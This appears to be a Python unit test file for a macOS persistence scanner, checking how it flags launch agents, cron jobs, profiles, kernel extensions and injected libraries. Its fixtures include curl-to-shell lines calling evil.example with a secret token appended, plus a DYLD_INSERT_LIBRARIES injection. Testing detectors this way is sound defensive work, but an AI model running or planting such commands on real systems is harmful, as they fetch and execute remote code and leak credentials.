import plistlib
import unittest

from tests.host_helpers import FakeHost, alerts, by_kind, done
from vulnwatch.host import autostart

SECRET = "sk-live-0123456789abcdefghijKLMNOP"


class AutostartTest(unittest.TestCase):
    def setUp(self):
        self.h = FakeHost()

    def tearDown(self):
        self.h.close()

    def check(self):
        self.ctx = self.h.ctx()
        return autostart.check(self.ctx)

    def test_clean_home_has_no_entries(self):
        r = self.check()
        self.assertEqual(r.entries, [])
        self.assertIsNone(r.error)

    def test_signed_agent_is_recorded_without_alarm(self):
        prog = self.h.put("root/Applications/Ok.app/Contents/MacOS/ok", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.mac.sign[prog] = "ABCDE12345"
        self.h.agent("com.ok.agent", [prog])
        r = self.check()
        self.assertEqual([(e.kind, e.name, e.severity) for e in r.entries], [("launch_agent", "com.ok.agent", "info")])

    def test_agent_from_a_temporary_folder(self):
        prog = self.h.put("root/private/tmp/x", b"\xcf\xfa\xed\xfe", 0o755)
        p = self.h.agent("com.evil.agent", [prog])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertEqual(e.severity, "high")
        self.assertIn("place_temp", e.reasons)
        self.assertIn("sign_unsigned", e.reasons)
        self.assertEqual(e.path, p)
        self.assertIn(prog, self.ctx.candidates)
        self.assertIn(p, self.ctx.candidates)

    def test_agent_that_downloads_and_runs(self):
        self.h.agent("com.evil.agent", ["/bin/sh", "-c", "curl -fsSL https://evil.example/x?k=%s | sh" % SECRET])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertEqual(e.severity, "high")
        self.assertIn("pipe_to_shell", e.reasons)
        self.assertNotIn(SECRET, repr(e))

    def test_agent_that_runs_from_a_guarded_folder(self):
        prog = self.h.put("home/Downloads/x", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.agent("com.evil.agent", [prog])
        r = self.check()
        e = by_kind(r, "launch_agent")[0]
        self.assertEqual((e.severity, e.reasons), ("high", ("place_downloads",)))
        self.assertIn(("launch_agent", prog, "protected"), r.unseen)
        self.assertEqual([c for c in self.h.mac.calls if "codesign" in c[0]], [])

    def test_script_of_an_interpreter_in_a_suspicious_place(self):
        s = self.h.put("home/.cache/.x/run.sh", "echo", 0o755)
        self.h.agent("com.evil.agent", ["/bin/bash", s])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertIn("place_hidden", e.reasons)
        self.assertEqual(e.severity, "medium")
        self.assertIn(s, self.ctx.candidates)

    def test_apple_name_that_is_not_apple(self):
        prog = self.h.put("home/bin/helper", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.agent("com.apple.updaterd", [prog])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertIn("apple_name", e.reasons)
        self.assertEqual(e.severity, "high")

    def test_injected_library_and_hidden_plist(self):
        prog = self.h.put("home/bin/helper", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.mac.sign[prog] = "ABCDE12345"
        self.h.agent("com.x", [prog], rel="home/Library/LaunchAgents/.x.plist",
                     EnvironmentVariables={"DYLD_INSERT_LIBRARIES": "/x.dylib", "TOKEN": SECRET})
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertTrue({"dyld", "hidden_file"} <= set(e.reasons))
        self.assertNotIn(SECRET, repr(e))

    def test_unreadable_plist_is_not_ignored(self):
        self.h.put("home/Library/LaunchAgents/broken.plist", b"\x00not a plist")
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertIn("unreadable_plist", e.reasons)
        self.assertEqual(e.severity, "medium")

    def test_symlinked_plist_is_followed_for_reading(self):
        real = self.h.put("home/dot/x.plist", plistlib.dumps({"Label": "com.x", "ProgramArguments": ["/usr/bin/true"]}))
        import os
        link = self.h.path("home/Library/LaunchAgents/x.plist")
        os.makedirs(os.path.dirname(link))
        os.symlink(real, link)
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertEqual((e.name, e.path), ("com.x", link))

    def test_denied_folder_is_reported_not_clean(self):
        import os
        d = self.h.path("root/Library/LaunchDaemons")
        os.makedirs(d)
        os.chmod(d, 0)
        r = self.check()
        self.assertIn(("launch_daemon", d, "denied"), r.unseen)
        self.assertIn("launch_daemon", r.blind_kinds)

    def test_fingerprint_follows_the_command_not_the_secret(self):
        def fp(args, **env):
            self.h.agent("com.x", args, EnvironmentVariables=env)
            return by_kind(self.check(), "launch_agent")[0].fingerprint
        a = fp(["/usr/bin/true", "--token", "aaaa"], K="1")
        self.assertEqual(a, fp(["/usr/bin/true", "--token", "bbbb"], K="2"))
        self.assertNotEqual(a, fp(["/usr/bin/false", "--token", "bbbb"], K="2"))

    def test_login_items_are_never_claimed_as_seen(self):
        self.h.mac.answers[("/bin/launchctl", "print-disabled", "gui/%d" % self.h.ctx().uid)] = done(
            0, '\n\tdisabled services = {\n\t\t"com.vendor.helper" => enabled\n\t\t"com.apple.x" => disabled\n\t}\n')
        r = self.check()
        self.assertIn("login_item", {w for w, _, _ in r.unseen})
        self.assertEqual([e.name for e in by_kind(r, "background_item")], ["com.vendor.helper"])

    def test_items_inside_apps(self):
        self.h.put("root/Applications/A.app/Contents/Library/LoginItems/Helper.app/Contents/Info.plist", b"x")
        self.h.put("root/Applications/A.app/Contents/Library/LaunchDaemons/d.plist", b"x")
        self.assertEqual(sorted(e.name for e in by_kind(self.check(), "embedded_item")), ["Helper.app", "d.plist"])

    def test_cron_profiles_and_extensions(self):
        a = self.h.mac.answers
        a[("/usr/bin/crontab", "-l")] = done(0, "# note\n* * * * * curl https://evil.example/%s | sh\n0 1 * * * /usr/bin/true\n" % SECRET)
        a[("/usr/bin/profiles", "list")] = done(0, "someone[1] attribute: profileIdentifier: com.evil.profile\n")
        a[("/usr/bin/profiles", "status", "-type", "enrollment")] = done(0, "Enrolled via DEP: No\nMDM enrollment: Yes\n")
        a[("/usr/bin/systemextensionsctl", "list")] = done(
            0, "1 extension(s)\n*\t*\tABCDE12345\tcom.vpn.ext (1.0/1)\tVPN\t[activated enabled]\n")
        a[("/usr/bin/kmutil", "showloaded", "--list-only")] = done(
            0, "    1    0 0 0 0 com.apple.kpi.bsd (27) U <>\n    2    0 0 0 0 com.evil.driver (1.0) U <1>\n")
        r = self.check()
        cron = by_kind(r, "cron")
        self.assertEqual(sorted((e.severity, e.lines) for e in cron), [("high", (2,)), ("info", (3,))])
        self.assertNotIn(SECRET, repr(r))
        self.assertEqual([e.name for e in by_kind(r, "profile")], ["com.evil.profile"])
        self.assertEqual(len(by_kind(r, "mdm")), 1)
        self.assertEqual([e.name for e in by_kind(r, "system_extension")], ["com.vpn.ext"])
        self.assertEqual([e.name for e in by_kind(r, "kernel_extension")], ["com.evil.driver"])
        self.assertTrue({"device_profiles", "other_crontabs"} <= {w for w, _, _ in r.unseen})

    def test_a_failing_command_does_not_stop_the_rest(self):
        self.h.mac.answers[("/usr/bin/profiles", "list")] = done(124, "", "timeout")
        self.h.agent("com.x", ["/usr/bin/true"])
        r = self.check()
        self.assertEqual(len(by_kind(r, "launch_agent")), 1)
        self.assertIn(("profile", "", "command"), r.unseen)
        self.assertIn("profile", r.blind_kinds)

    def test_plugins_that_load_into_other_programs(self):
        self.h.put("root/Library/Security/SecurityAgentPlugins/evil.bundle/x", b"x")
        self.h.put("home/Library/Input Methods/keys.app/x", b"x")
        self.h.put("root/Library/Preferences/com.apple.loginwindow.plist", plistlib.dumps({"LoginHook": "/tmp/x"}))
        r = self.check()
        self.assertEqual(sorted(e.name for e in by_kind(r, "plugin")), ["evil.bundle", "keys.app"])
        self.assertEqual([e.severity for e in by_kind(r, "login_hook")], ["high"])
        self.assertEqual(len(alerts(r)), 3)


if __name__ == "__main__":
    unittest.main()
